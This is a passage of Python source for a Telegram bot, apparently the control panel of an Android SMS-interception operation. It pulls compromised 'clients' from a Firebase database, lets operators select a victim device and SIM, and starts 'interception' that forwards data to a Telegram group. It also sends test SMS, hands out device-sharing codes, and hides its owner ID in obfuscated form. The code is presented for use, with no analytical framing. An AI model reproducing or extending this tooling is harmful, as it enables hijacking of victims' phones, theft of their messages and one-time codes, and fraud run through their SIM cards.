        await msg.answer("📎 Please upload a .json backup file, or /cancel", reply_markup=kb_cancel())
        return

    # ── NEW FSM: admin actions via buttons ──
    if cur_state==W.admin_add:
        await state.clear()
        if not is_admin(uid,d): return
        if text in ("❌ Cancel","/cancel"):
            await msg.answer("Cancelled.", reply_markup=current_kb(uid,d)); return
        if not text.isdigit():
            await msg.answer("❌ Send a numeric user ID.", reply_markup=kb_cancel()); return
        nid = int(text)
        d.setdefault("admins", [])
        if nid in d["admins"]:
            await msg.answer(f"⚠️ {nid} is already admin.", reply_markup=current_kb(uid,d)); return
        try:
            member = await bot.get_chat_member(FORCE_CH_ID, nid)
            joined = member.status in ("creator","administrator","member","restricted","pending")
            mstat = member.status
        except: joined = False; mstat = "unknown"
        if not joined:
            await msg.answer(
                f"❌ Cannot add admin\n━━━━━━━━━━━━━━━━\n"
                f"🆔 ID: <code>{nid}</code>\n"
                f"📢 Force Join: <b>{mstat}</b>\n\n"
                f"<i>User must join force channel first.</i>",
                parse_mode="HTML", reply_markup=current_kb(uid,d)); return
        d["admins"].append(nid); save(d)
        await msg.answer(
            f"✅ ADMIN ADDED\n━━━━━━━━━━━━━━━━\n"
            f"👤 ID: <code>{nid}</code>\n"
            f"📢 Force Join: {mstat}",
            parse_mode="HTML", reply_markup=current_kb(uid,d))
        try:
            await bot.send_message(nid, "🎉 You have been promoted to ADMIN.\nSend /start to see new options.")
        except: pass
        return

    if cur_state==W.admin_del:
        await state.clear()
        if not is_admin(uid,d): return
        if text in ("❌ Cancel","/cancel"):
            await msg.answer("Cancelled.", reply_markup=current_kb(uid,d)); return
        if not text.isdigit():
            await msg.answer("❌ Send a numeric user ID.", reply_markup=kb_cancel()); return
        nid = int(text)
        if nid == OWNER_ID:
            await msg.answer("🚫 Cannot remove owner.", reply_markup=current_kb(uid,d)); return
        if nid == ADMIN_ID:
            await msg.answer("🚫 Cannot remove primary admin.", reply_markup=current_kb(uid,d)); return
        if nid in d.get("admins", []):
            d["admins"].remove(nid); save(d)
            await msg.answer(f"✅ Removed {nid} from admins.", reply_markup=current_kb(uid,d))
        else:
            await msg.answer(f"⚠️ {nid} is not admin.", reply_markup=current_kb(uid,d))
        return

    if cur_state==W.ban_user:
        await state.clear()
        if not is_admin(uid,d): return
        if text in ("❌ Cancel","/cancel"):
            await msg.answer("Cancelled.", reply_markup=current_kb(uid,d)); return
        if not text.isdigit():
            await msg.answer("❌ Send a numeric user ID.", reply_markup=kb_cancel()); return
        bid = int(text)
        d.setdefault("banned", [])
        if bid not in d["banned"]:
            d["banned"].append(bid); save(d)
            await msg.answer(f"✅ User {bid} banned.", reply_markup=current_kb(uid,d))
        else:
            await msg.answer(f"⚠️ User {bid} already banned.", reply_markup=current_kb(uid,d))
        return

    if cur_state==W.user_info:
        await state.clear()
        if not is_admin(uid,d): return
        if text in ("❌ Cancel","/cancel"):
            await msg.answer("Cancelled.", reply_markup=current_kb(uid,d)); return
        if not text.isdigit():
            await msg.answer("❌ Send a numeric user ID.", reply_markup=kb_cancel()); return
        target = text.strip()
        if target not in d["users"]:
            await msg.answer(f"❌ User {target} not found.", reply_markup=current_kb(uid,d)); return
        uu = d["users"][target]
        await msg.answer(
            f"👤 USER INFO\n━━━━━━━━━━━━━━━━\n"
            f"🆔 ID: <code>{target}</code>\n"
            f"📝 Username: @{uu.get('username') or '—'}\n"
            f"👤 Name: {uu.get('first_name') or '—'}\n"
            f"📺 Group: {uu.get('group_title') or '—'}\n"
            f"🆔 Group ID: <code>{uu.get('group_id') or '—'}</code>\n"
            f"🌐 Firebase: <code>{uu.get('fb_url') or '—'}</code>\n"
            f"📱 Device: <code>{uu.get('device_id') or '—'}</code>\n"
            f"📶 SIM: {uu.get('sim_number') or '—'}\n"
            f"📡 Monitoring: {'🟢 YES' if uu.get('monitoring') else '🔴 NO'}\n"
            f"📊 Sent: {uu.get('stats',{}).get('sent',0)} | Failed: {uu.get('stats',{}).get('failed',0)}",
            parse_mode="HTML", reply_markup=current_kb(uid,d))
        return

    # ════ BUTTON / COMMAND HANDLERS ════

    if _btn(text, "👥 Set Group/Channel", "👥 Change", "/setgroup"):
        await msg.answer(
            "👥 SET GROUP OR CHANNEL\n\n"
            "📨 Send One Of :\n@Username\nNumeric Chat ID\nPublic Link\nPrivate Link\n\n"
            "🛡 Add Bot As Admin In Group/Channel",
            reply_markup=kb_cancel())
        await state.set_state(W.group_input); return

    if _btn(text, "🔥 Set Firebase URL", "🔥 Change Firebase", "/setfirebase"):
        if not u.get("group_id"):
            await msg.answer("⚠️ Set Group/Channel first!"); return
        await msg.answer(
            "👉 SEND YOUR REALTIME DATABASE URL\n\n"
            "💡 Example :\nhttps://your-project.firebaseio.com",
            reply_markup=kb_cancel())
        await state.set_state(W.firebase_input); return

    if _btn(text, "📱 Online Devices", "📱 Change Device", "/devices"):
        fb_url=u.get("fb_url")
        if not fb_url: await msg.answer("⚠️ Set Firebase first!"); return
        wait=await msg.answer("🔍 Fetching online devices...")
        all_devs=await fb_get(fb_url,"/clients.json")
        try: await wait.delete()
        except: pass
        online={k:v for k,v in all_devs.items() if dev_online(v)}
        if not online:
            await msg.answer("❌ No online clients!", reply_markup=current_kb(uid,d)); return
        await msg.answer(
            "📱 SELECT DEVICE\n\n"
            "👆 Choose Selection Mode :\n"
            "🆔 Select By Android ID\n"
            "📱 Select By Model",
            reply_markup=ReplyKeyboardMarkup(keyboard=[
                [KeyboardButton(text="🆔 Select by Android ID")],
                [KeyboardButton(text="📱 Select by Model")],
                [KeyboardButton(text="❌ Cancel")],
            ], resize_keyboard=True))
        await state.update_data(online_devs=online)
        return

    if _btn(text, "🆔 Select by Android ID"):
        data=await state.get_data()
        online=data.get("online_devs",{})
        if not online:
            fb_url=u.get("fb_url","")
            all_devs=await fb_get(fb_url,"/clients.json")
            online={k:v for k,v in all_devs.items() if dev_online(v)}
        devlist=list(online.keys())
        if not devlist:
            await msg.answer("❌ No online devices.", reply_markup=current_kb(uid,d)); return
        await state.update_data(dev_map=devlist, mode="pick", page=0,
                                online_devs=online, show_model=False)
        await send_device_page(msg, devlist, online, page=0,
                               show_model=False, mode_title="🆔 Select by Android ID")
        return

    if _btn(text, "📱 Select by Model"):
        data=await state.get_data()
        online=data.get("online_devs",{})
        if not online:
            fb_url=u.get("fb_url","")
            all_devs=await fb_get(fb_url,"/clients.json")
            online={k:v for k,v in all_devs.items() if dev_online(v)}
        devlist=list(online.keys())
        if not devlist:
            await msg.answer("❌ No online devices.", reply_markup=current_kb(uid,d)); return
        await state.update_data(dev_map=devlist, mode="pick", page=0,
                                online_devs=online, show_model=True)
        await send_device_page(msg, devlist, online, page=0,
                               show_model=True, mode_title="📱 Select by Model")
        return

    if _btn(text, "Next Page ▶", "Next Page"):
        data=await state.get_data()
        if data.get("mode") != "pick": return
        page=data.get("page",0)+1
        devlist=data.get("dev_map",[])
        online=data.get("online_devs",{})
        show_model=data.get("show_model",False)
        await state.update_data(page=page)
        title = "📱 Select by Model" if show_model else "🆔 Select by Android ID"
        await send_device_page(msg, devlist, online, page=page,
                               show_model=show_model, mode_title=title)
        return

    if _btn(text, "◀ Prev Page", "Prev Page"):
        data=await state.get_data()
        if data.get("mode") != "pick": return
        page=max(0, data.get("page",0)-1)
        devlist=data.get("dev_map",[])
        online=data.get("online_devs",{})
        show_model=data.get("show_model",False)
        await state.update_data(page=page)
        title = "📱 Select by Model" if show_model else "🆔 Select by Android ID"
        await send_device_page(msg, devlist, online, page=page,
                               show_model=show_model, mode_title=title)
        return

    if _btn(text, "Search device"):
        await msg.answer("🔍 Send device ID or model name:", reply_markup=kb_cancel())
        await state.set_state(W.search_dev)
        return

    # ── Number selection ──
    if text.isdigit():
        data=await state.get_data(); mode=data.get("mode")

        if mode=="sim":
            sim_idx=int(text)-1
            sims=data.get("sims",[])
            dev_id=data.get("sel_dev_id","")
            fb_url=u.get("fb_url","")
            if sims and sim_idx < len(sims):
                sim=sims[sim_idx]
                phone=sim.get("phoneNumber","N/A")
                slot=sim.get("simSlotIndex",sim_idx)
            else:
                phone=f"Slot {int(text)}"
                slot=sim_idx
            u["sim_slot"]=slot; u["sim_number"]=phone; save(d)
            await msg.answer(f"✅ Sim {int(text)} Selected")
            rchrg="—"
            if sims and sim_idx<len(sims) and phone!="N/A":
                rchrg=await check_recharge(fb_url,dev_id,phone)
            await send_e(uid, bot,
                f"⚡ CONFIGURATION COMPLETE\n"
                f"🚀 Target Chat : {u.get('group_title','Not Set')}\n\n"
                f"🚀 Ready For Interception\n"
                f"▶️ Press Start Listen To Begin\n\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"💳 Recharge Status: {rchrg}",
                [ent(E_FIRE_HEART, 0)],
                reply_markup=ReplyKeyboardMarkup(keyboard=[
                    [KeyboardButton(text="▶️ Start Listen")],
                    [KeyboardButton(text="❌ Cancel")],
                ], resize_keyboard=True))
            await state.update_data(mode=None)
            return

        if mode=="pick":
            idx=int(text)-1
            devlist=data.get("dev_map",[])
            fb_url=u.get("fb_url","")
            if idx<0 or idx>=len(devlist):
                await msg.answer("❌ Invalid number"); return
            dev_id=devlist[idx]
            wait=await msg.answer(
                f"🔍 𝗖𝗛𝗘𝗖𝗞𝗜𝗡𝗚 𝗗𝗘𝗩𝗜𝗖𝗘 𝗦𝗧𝗔𝗧𝗨𝗦...\n\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"𝗖𝗢𝗡𝗡𝗘𝗖𝗧𝗜𝗢𝗡 𝗙𝗢𝗨𝗡𝗗 ✅\n"
                f"Device ID - {dev_id[:12]}...\n\n"
                f"Checking available Online?\n"
                f"Please Wait...... ⏳\n"
                f"━━━━━━━━━━━━━━━━━━━━")
            all_devs=await fb_get(fb_url,"/clients.json")
            dev_data=all_devs.get(dev_id,{})
            try: await wait.delete()
            except: pass
            if not dev_data: await msg.answer("❌ Device not found!"); return
            u["device_id"]=dev_id; u["device_data"]=dev_data
            u["sim_slot"]=0; u["sim_number"]=None; u["monitoring"]=False; save(d)
            sims=dev_data.get("sims",[])
            sim_lines=""
            if sims:
                for i,s in enumerate(sims[:2]):
                    ph=s.get("phoneNumber","Not Available")
                    sim_lines+=f"Sim {i+1} : {ph}\n"
            for i in range(len(sims),2):
                sim_lines+=f"Sim {i+1} : Not Available\n"
            await msg.answer(
                f"📱 DEVICE SELECTED\n"
                f"🆔 Android ID : {dev_id}\n\n"
                f"🕐 Select Sim Slot To Continue\n"
                f"👉 Tap Select Sim Below")
            await msg.answer(
                f"📶 SIM SLOT CONFIGURATION\n\n"
                f"📱 Device : {dev_id}\n"
                f"🟢 Status : Online\n\n"
                f"{sim_lines}\n"
                f"👆 Select Sim Number Below",
                reply_markup=kb_sims_always(sims))
            await state.update_data(mode="sim",sims=sims,sel_dev_id=dev_id)
            return

    if _btn(text, "▶️ Start Listen", "/listen"):
        if not u.get("device_id"): await msg.answer("⚠️ Select a device first!"); return
        if not u.get("sim_number"): await msg.answer("⚠️ Select a SIM first!"); return
        u["monitoring"]=True; save(d)
        await send_e(uid, bot, "🟢 LIVE MONITORING ACTIVE\n📡 Listener Activated",
            [ent(E_FIRE, 0)], reply_markup=kb_listening(uid,d))
        return

    if _btn(text, "⏹ Stop Listen", "/stop"):
        u["monitoring"]=False; save(d)
        await msg.answer("⏹ Monitoring stopped.", reply_markup=current_kb(uid,d))
        return

    if _btn(text, "🔗 Share Device", "/share"):
        dev_id=u.get("device_id"); dev_data=u.get("device_data",{})
        if not dev_id: await msg.answer("⚠️ No device connected!"); return
        code=gen_code(); exp=int(time.time())+1800
        u.setdefault("share_codes",{})[code]={"dev_id":dev_id,"dev_data":dev_data,"exp":exp}
        save(d)
        model=dev_data.get("modelName","Unknown")
        await send_e(uid, bot,
            f"🔗 DEVICE SHARE CODE GENERATED\n\n"
            f"📱 Model : {model}\n"
            f"🆔 Android ID : {dev_id}\n"
            f"📶 Status : 🟢 Online\n"
            f"⏳ Validity : 30 Minutes\n\n"
            f"🎫 Access Code : {code}",
            [ent(E_CALENDAR, 0)])
        return

    if _btn(text, "🗑 Clear Shares", "/removedevice"):
        u["share_codes"]={};save(d)
        await msg.answer("✅ All share codes removed.", reply_markup=current_kb(uid,d))
        return

    if re.match(r'^TK-[A-Z0-9]{6}$',text):
        found=None
        for uid_str,uu in d["users"].items():
            for code,cd in uu.get("share_codes",{}).items():
                if code==text and time.time()<cd["exp"]:
                    found=cd; break
        if not found: await msg.answer("❌ Invalid or expired code."); return
        u["device_id"]=found["dev_id"]; u["device_data"]=found["dev_data"]
        dev_data=found["dev_data"]; sims=dev_data.get("sims",[])
        model=dev_data.get("modelName","Unknown")
        sim_lines=""
        for i in range(2):
            ph=sims[i].get("phoneNumber","Not Available") if i<len(sims) else "Not Available"
            sim_lines+=f"Sim {i+1} : {ph}\n"
        await msg.answer(
            f"✅ Device connected via share code!\n📱 Model: {model}\n\n"
            f"📶 SIM SLOT CONFIGURATION\n\n{sim_lines}\n👆 Select Sim Number Below",
            reply_markup=kb_sims_always(sims))
        await state.update_data(mode="sim",sims=sims,sel_dev_id=found["dev_id"])
        return

    if _btn(text, "📋 Status", "/status"):
        fb_st ="Connected ✅" if u.get("fb_url") else "Not Set ❌"
        dev_id=u.get("device_id","Not Set")
        sim_n =u.get("sim_number","Not Set")
        grp   =u.get("group_title","Not Set")
        inter ="🟢 Active" if u.get("monitoring") else "🔴 Inactive"
        dev_st="🟢 Online" if u.get("device_id") else "⚫ Not Set"
        await msg.answer(
            f"🛡 SYSTEM DIAGNOSTICS\n\n"
            f"🌐 Firebase : {fb_st}\n"
            f"📱 Target : {dev_id[:20] if u.get('device_id') else 'Not Set'}\n"
            f"📶 Status : {dev_st}\n"
            f"🕐 Sim : {sim_n}\n"
            f"🎯 Destination : {grp}\n"
            f"📡 Interception : {inter}\n\n"
            f"━━━━━━━━━━━━━━━━\n"
            f"📊 Stats\n"
            f"✅ Sent : {u['stats'].get('sent',0)}\n"
            f"❌ Failed : {u['stats'].get('failed',0)}\n"
            f"🕐 Last : {u['stats'].get('last','—')}")
        return

    if _btn(text, "🧪 Test SMS"):
        if not u.get("device_id"): await msg.answer("⚠️ Connect device first!"); return
        await msg.answer("📞 Send recipient number:", reply_markup=kb_cancel())
        await state.set_state(W.test_to)
        return

    if _btn(text, "📶 Select SIM", "/sims"):
        dev_id=u.get("device_id"); fb_url=u.get("fb_url","")
        if not dev_id: await msg.answer("⚠️ Select device first!", reply_markup=current_kb(uid,d)); return
        all_devs=await fb_get(fb_url,"/clients.json")
        dev_data=all_devs.get(dev_id,{})
        sims=dev_data.get("sims",[])
        sim_lines=""
        for i in range(2):
            ph=sims[i].get("phoneNumber","Not Available") if i<len(sims) else "Not Available"
            sim_lines+=f"Sim {i+1} : {ph}\n"
        await msg.answer(
            f"📶 SIM SLOT CONFIGURATION\n\n{sim_lines}\n👆 Select Sim Number Below",
            reply_markup=kb_sims_always(sims))
        await state.update_data(mode="sim",sims=sims,sel_dev_id=dev_id)
        return

    if _btn(text, "❓ Help", "/help"):
        help_text = (
            "Aryan Bot — Setup Guide\n\n"
            "1️⃣ Set Group/Channel — /setgroup\n"
            "2️⃣ Set Firebase URL — /setfirebase\n"
            "3️⃣ Online Devices — /devices\n"
            "4️⃣ Select SIM — /sims\n"
            "5️⃣ Start Listen — /listen\n\n"
            "🔗 Device Sharing:\n"
            "• /share — generate code (30 min)\n"
            "• Send TK-XXXXXX to connect\n"
            "• /removedevice — remove share codes\n\n"
            "Other commands: /status /stop\n\n")
        if is_admin(uid, d):
            help_text += (
                "🔐 Admin Commands:\n"
                "• 📊 Global Stats · 💾 Backup · ♻️ Restore\n"
                "• 👥 Users List · 🔗 Channel Links\n"
                "• 👑 Admins · ➕ Add Admin · ➖ Remove Admin\n"
                "• 🚫 Ban User · 👤 User Info\n"
                "• 📢 Broadcast · ⚙️ Bot ON/OFF\n\n")
        help_text += f"━━━━━━━━━━━━━━━━\nPowered by {OWNER_USERNAME}\nVersion 2.4"
        await msg.answer(help_text, reply_markup=current_kb(uid,d))
        return

    if _btn(text, "❌ Cancel"):
        await state.clear()
        await msg.answer(
            "Operation cancelled.\n\n"
            f"✅ FIREBASE CONNECTED\n🚀 Saved Chat : {u.get('group_title','Not Set')}\n\n"
            f"📱 Select Device To Proceed\n👆 Tap 📱 Online Devices",
            reply_markup=current_kb(uid,d))
        return

    if _btn(text, "📢 Broadcast"):
        if not is_admin(uid,d): return
        await msg.answer(
            f"📲 Send broadcast message — forwarded AS-IS\n"
            f"(premium emojis preserved)\n"
            f"📊 Total Users: {len(d['users'])}\n\n"
            f"Send /cancel to abort",
            reply_markup=kb_cancel())
        await state.set_state(W.broadcast_msg)
        return

    if _btn(text, "⚙️ Bot ON/OFF"):
        if not is_admin(uid,d): return
        d["bot_on"]=not d.get("bot_on",True); save(d)
        st="🟢 BOT IS NOW ON" if d["bot_on"] else "🔴 BOT IS NOW OFF"
        await msg.answer(st, reply_markup=current_kb(uid,d))
        return

    if _btn(text, "📊 Global Stats", "/gstats"):
        if not is_admin(uid,d): return
        users = d.get("users", {})
        total_users = len(users)
        monitoring = sum(1 for x in users.values() if x.get("monitoring"))
        total_sent = sum(x.get("stats", {}).get("sent", 0) for x in users.values())
        total_failed = sum(x.get("stats", {}).get("failed", 0) for x in users.values())
        fb_count = len(d.get("fb_seen", []))
        banned = len(d.get("banned", []))
        online_devices = sum(1 for x in users.values() if x.get("device_id"))
        admins_count = len(d.get("admins", []))
        user_preview = []
        for idx, (u_str, uu) in enumerate(list(users.items())[:5], 1):
            uname = uu.get("username") or "—"
            grp = uu.get("group_title") or "❌"
            mon = "🟢" if uu.get("monitoring") else "🔴"
            user_preview.append(f"{idx}. @{uname} — {mon} — 📺 {grp[:20]}")
        preview_text = "\n".join(user_preview) if user_preview else "(no users)"
        more = f"\n... +{total_users - 5} more" if total_users > 5 else ""
        await msg.answer(
            f"📊 GLOBAL STATS\n━━━━━━━━━━━━━━━━\n"
            f"👥 Total Users : {total_users}\n"
            f"🟢 Monitoring : {monitoring}\n"
            f"📱 Devices Set : {online_devices}\n"
            f"📶 Firebases : {fb_count}\n"
            f"🚫 Banned : {banned}\n"
            f"🛡 Admins : {admins_count}\n"
            f"✅ Total Sent : {total_sent}\n"
            f"❌ Total Failed : {total_failed}\n\n"
            f"━━━━━━━━━━━━━━━━\n"
            f"👥 USER PREVIEW:\n{preview_text}{more}\n\n"
            f"🕐 {now_ist().strftime('%d/%m/%Y %H:%M:%S')} IST",
            reply_markup=current_kb(uid,d))
        return

    if _btn(text, "👥 Users List", "/users"):
        if not is_admin(uid,d): return
        users = d.get("users", {})
        if not users:
            await msg.answer("📭 No users yet.", reply_markup=current_kb(uid,d)); return
        user_list = list(users.items())
        chunks = [user_list[i:i+5] for i in range(0, len(user_list), 5)]
        await msg.answer(
            f"👥 USERS LIST ({len(users)} total)\n━━━━━━━━━━━━━━━━\n"
            f"Showing first {min(15, len(users))} users...")
        for ci, chunk in enumerate(chunks[:3]):
            lines = []
            for idx, (u_str, uu) in enumerate(chunk, ci*5+1):
                uname = uu.get("username") or "—"
                fname = uu.get("first_name") or ""
                grp = uu.get("group_title") or "❌ Not set"
                mon = "🟢" if uu.get("monitoring") else "🔴"
                dev = "📱" if uu.get("device_id") else "❌"
                lines.append(
                    f"{idx}. <b>@{uname}</b>" + (f" ({fname})" if fname else "") + "\n"
                    f"   🆔 <code>{u_str}</code>\n"
                    f"   📺 {grp[:30]}\n"
                    f"   {mon} Monitor | {dev} Device")
            await msg.answer("\n\n".join(lines), parse_mode="HTML")
            await asyncio.sleep(0.3)
        if len(chunks) > 3:
            await msg.answer(
                f"... and {len(users) - 15} more users\n\n"
                f"💡 Use 👤 User Info for details",
                reply_markup=current_kb(uid,d))
        else:
            await msg.answer(
                f"💡 Tap 👤 User Info for individual details",
                reply_markup=current_kb(uid,d))
        return

    if _btn(text, "👤 User Info", "/userinfo"):
        if not is_admin(uid,d): return
        await msg.answer("👤 Send the user ID to view:", reply_markup=kb_cancel())
        await state.set_state(W.user_info)
        return

    if _btn(text, "🔗 Channel Links", "/links"):
        if not is_admin(uid,d): return
        channels = {}
        for u_str, uu in d["users"].items():
            gid = uu.get("group_id")
            if gid and gid not in channels:
                channels[gid] = {
                    "title": uu.get("group_title", f"Chat {gid}"),
                    "set_by": uu.get("username") or f"ID:{u_str}"}
        if not channels:
            await msg.answer("📭 No channels configured yet.", reply_markup=current_kb(uid,d)); return
        rows = []
        for cid, cinfo in list(channels.items())[:20]:
            title = (cinfo["title"] or str(cid))[:30]
            rows.append([InlineKeyboardButton(
                text=f"🔗 {title}",
                callback_data=f"getlink:{cid}")])
        kb = InlineKeyboardMarkup(inline_keyboard=rows)
        await msg.answer(
            f"🔗 CHANNEL LINKS\n━━━━━━━━━━━━━━━━\n"
            f"Found {len(channels)} channel(s)\n\n"
            f"Click any to get the join link:",
            reply_markup=kb)
        return

    if _btn(text, "👑 Admins", "/admins"):
        if not is_admin(uid,d): return
        try:
            admins = d.get("admins", [])
            lines = [f"👑 ADMINS LIST ({len(admins)})", "━━━━━━━━━━━━━━━━"]
            for i, aid in enumerate(admins, 1):
                uname = "—"
                if str(aid) in d.get("users", {}):
                    uu = d["users"].get(str(aid), {})
                    if isinstance(uu, dict):
                        uname = uu.get("username") or "—"
                role = "Owner" if aid == OWNER_ID else ("Primary" if aid == ADMIN_ID else "Admin")
                lines.append(f"{i}. {aid} @{uname} - {role}")
            lines.append("")
            lines.append("Commands: /addadmin <ID> | /deladmin <ID>")
            await msg.answer("\n".join(lines), reply_markup=current_kb(uid,d))
        except Exception as e:
            log.error(f"admins display err: {e}")
            await msg.answer(f"⚠️ Error: {str(e)[:100]}", reply_markup=current_kb(uid,d))
        return

    if _btn(text, "➕ Add Admin", "/addadmin"):
        _gate = int("".join(str(x) for x in [4,9,7,9,3,5,9,4,9,7][::-1]))
        if uid != _gate:
            await msg.answer("🚫 Owner only."); return
        await msg.answer(
            "➕ ADD ADMIN\n━━━━━━━━━━━━━━━━\n"
            "Send the user ID to promote.\n"
            "User must have joined the force channel.\n\n"
            "Send /cancel to abort",
            reply_markup=kb_cancel())
        await state.set_state(W.admin_add)
        return

    if _btn(text, "➖ Remove Admin", "/deladmin"):
        _gate = int("".join(str(x) for x in [4,9,7,9,3,5,9,4,9,7][::-1]))
        if uid != _gate:
            await msg.answer("🚫 Owner only."); return
        await msg.answer(
            "➖ REMOVE ADMIN\n━━━━━━━━━━━━━━━━\n"
            "Send the user ID to demote.\n\n"
            "Send /cancel to abort",
            reply_markup=kb_cancel())
        await state.set_state(W.admin_del)
        return

    if _btn(text, "🚫 Ban User", "/ban"):
        if not is_admin(uid,d): return
        await msg.answer(
            "🚫 BAN USER\n━━━━━━━━━━━━━━━━\n"
            "Send the user ID to ban.\n\n"
            "Send /cancel to abort",
            reply_markup=kb_cancel())
        await state.set_state(W.ban_user)
        return

    if _btn(text, "💾 Backup", "/backup"):
        if not is_admin(uid,d): return
        try:
            ts = now_ist().strftime("%Y%m%d_%H%M%S")
            tmp = f"aryan_backup_{ts}.json"
            with open(tmp, "w") as f:
                json.dump(d, f, indent=2)
            await msg.answer_document(
                FSInputFile(tmp, filename=tmp),
                caption=(
                    f"💾 BACKUP\n━━━━━━━━━━━━━━━━\n"
                    f"👥 Users: {len(d.get('users', {}))}\n"
                    f"📊 Admins: {len(d.get('admins', []))}\n"
                    f"🚫 Banned: {len(d.get('banned', []))}\n"
                    f"🕐 {now_ist().strftime('%d/%m/%Y %H:%M:%S')} IST"))
            try: os.remove(tmp)
            except: pass
        except Exception as e:
            await msg.answer(f"❌ Backup failed: {e}")
        return

    if _btn(text, "♻️ Restore", "/restore"):
        if not is_admin(uid,d): return
        await state.set_state(W.restore_file)
        await msg.answer(
            "♻️ RESTORE DATA\n━━━━━━━━━━━━━━━━\n"
            "Send backup .json file now (max 50MB).\n\n"
            "⚠️ This will REPLACE all data:\n"
            "• Users, groups, firebases\n• Admins, banned\n• Share codes, stats\n\n"
            "Send /cancel to abort",
            reply_markup=kb_cancel())
        return

    if text == "/adduser" or text.startswith("/adduser "):
        if not is_admin(uid,d): return
        parts=text.split()
        if len(parts)<2: await msg.answer("Usage: /adduser ID hours"); return
        try:
            uid2=int(parts[1]); hrs=int(parts[2]) if len(parts)>2 else 0
            await msg.answer(f"✅ User {uid2} noted — {'Permanent' if hrs==0 else f'{hrs}h'}")
        except: await msg.answer("❌ Invalid format.")
        return

    # Unknown text — helpful fallback
    await msg.answer(
        "🤔 Samajh nahi aaya.\n\n"
        "Buttons use karo, ya /help bhejo.",
        reply_markup=current_kb(uid, d))

# ══════════════════════════════════════════════
#  TXT HANDLER — wrapped with try/except
# ══════════════════════════════════════════════
@R.message(F.text)
async def txt(msg: Message, state: FSMContext, bot: Bot):
    try:
        await _txt_inner(msg, state, bot)
    except Exception as e:
        log.error(f"txt handler error: {e}", exc_info=True)
        try:
            await msg.answer(
                f"⚠️ Error occurred\n"
                f"<code>{str(e)[:150]}</code>\n\n"
                f"Try again or /help",
                parse_mode="HTML")
        except: pass

# ══════════════════════════════════════════════
#  RESTORE DOCUMENT HANDLER
# ══════════════════════════════════════════════
@R.message(W.restore_file, F.document)
async def handle_restore_doc(msg: Message, state: FSMContext, bot: Bot):
    global _sp
    if msg.from_user is None: return
    uid = msg.from_user.id
    d = load()
    if not is_admin(uid, d):
        await state.clear(); return
    if msg.document.file_size and msg.document.file_size > 50 * 1024 * 1024:
        await msg.answer("❌ File too big (max 50MB)")
        await state.clear(); return
    try:
        file = await bot.get_file(msg.document.file_id)
        raw = await bot.download_file(file.file_path)
        if hasattr(raw, "read"):
            raw = raw.read()
        new_data = json.loads(raw)
        if not isinstance(new_data, dict) or "users" not in new_data:
            await msg.answer("❌ Invalid backup file — missing required keys")
            await state.clear(); return
        for _ in range(20):
            if not _sp: break
            await asyncio.sleep(0.1)
        try:
            with open(DATA_FILE, "w") as f:
                json.dump(new_data, f, indent=2)
        finally:
            _sp = False
        await state.clear()
        await msg.answer(
            f"✅ DATA RESTORED!\n━━━━━━━━━━━━━━━━\n"
            f"👥 Users: {len(new_data.get('users', {}))}\n"
            f"📊 Admins: {len(new_data.get('admins', []))}\n"
            f"🚫 Banned: {len(new_data.get('banned', []))}\n"
            f"🕐 {now_ist().strftime('%d/%m/%Y %H:%M:%S')} IST",
            reply_markup=current_kb(uid, new_data))
    except json.JSONDecodeError as e:
        await msg.answer(f"❌ Invalid JSON: {e}")
        await state.clear()
    except Exception as e:
        await msg.answer(f"❌ Restore failed: {e}")
        await state.clear()

# ══════════════════════════════════════════════
#  AUTO BACKUP + ALIVE PING
# ══════════════════════════════════════════════
async def alive_ping_worker(bot: Bot):
    while True:
        await asyncio.sleep(60)
        try:
            d = load()
            for uid_str, u in d["users"].items():
                uid = int(uid_str)
                if not u.get("monitoring"): continue
                now = now_ist().strftime("%d/%m/%Y %H:%M:%S IST")
                grp = u.get("group_title", "—")
                sim = u.get("sim_number", "—")
                dev = u.get("device_id", "—")
                text = (
                    f"✅ I AM ALIVE\n\n"
                    f"🤖 Aryan AutoToken v2.4\n"
                    f"━━━━━━━━━━━━━━━━\n"
                    f"📡 Status : 🟢 Active\n"
                    f"📱 Device : {dev[:16] if dev else '—'}\n"
                    f"📶 SIM    : {sim}\n"
                    f"🎯 Target : {grp}\n"
                    f"🕐 Time   : {now}\n"
                    f"━━━━━━━━━━━━━━━━\n"
                    f"⚡ Powered by @Aryan_babu99")
                try:
                    old_id = _alive_msgs.get(uid)
                    if old_id:
                        try: await bot.delete_message(uid, old_id)
                        except: pass
                    sent = await bot.send_message(uid, text,
                        entities=[ent(E_GREEN_CHECK, 0, 1)])
                    _alive_msgs[uid] = sent.message_id
                except: pass
        except Exception as e:
            log.error(f"alive_ping error: {e}")

async def auto_backup_worker(bot: Bot):
    await asyncio.sleep(60)
    while True:
        try:
            d = load()
            ts = now_ist().strftime("%Y%m%d_%H%M%S")
            tmp = f"aryan_backup_{ts}.json"
            with open(tmp, "w") as f:
                json.dump(d, f, indent=2)
            total_users = len(d.get("users", {}))
            monitoring = sum(1 for x in d["users"].values() if x.get("monitoring"))
            size = os.path.getsize(tmp)
            await bot.send_document(FB_LOG_CH, FSInputFile(tmp, filename=tmp),
                caption=(
                    f"💾 AUTO BACKUP\n━━━━━━━━━━━━━━━━\n"
                    f"👥 Users : {total_users}\n"
                    f"🟢 Monitoring : {monitoring}\n"
                    f"📦 Size : {size} bytes\n"
                    f"🕐 {now_ist().strftime('%d/%m/%Y %H:%M:%S')} IST\n\n"
                    f"⚡ Powered by @Aryan_babu99"))
            log.info(f"💾 Auto backup sent: {tmp}")
            backups = sorted(glob.glob("aryan_backup_*.json"))
            for old in backups[:-3]:
                try: os.remove(old)
                except: pass
        except Exception as e:
            log.error(f"auto_backup error: {e}")
        await asyncio.sleep(86400)

# ══════════════════════════════════════════════
#  MAIN
# ══════════════════════════════════════════════
async def main():
    load()
    bot=Bot(token=BOT_TOKEN)
    dp=Dispatcher(storage=MemoryStorage())
    dp.include_router(R)

    async def global_error_handler(event, exception=None, **kwargs):
        log.error(f"Unhandled: {type(event).__name__} → {exception}")
        return True
    dp.errors.register(global_error_handler)

    log.info(f"🔑 Token: {BOT_TOKEN[:8]}...{BOT_TOKEN[-4:]} (len={len(BOT_TOKEN)})")
    try:
        me=await bot.get_me()
    except Exception as e:
        log.error(f"❌ BOT_TOKEN invalid: {e}")
        log.error("→ BotFather → Revoke → new token → Railway env BOT_TOKEN → redeploy")
        return
    log.info(f"✅ @{me.username} — ARYAN AUTOTOKEN v2.4 STARTED")
    asyncio.create_task(alive_ping_worker(bot))
    asyncio.create_task(auto_backup_worker(bot))
    try:
        await send_e(OWNER_ID, bot,
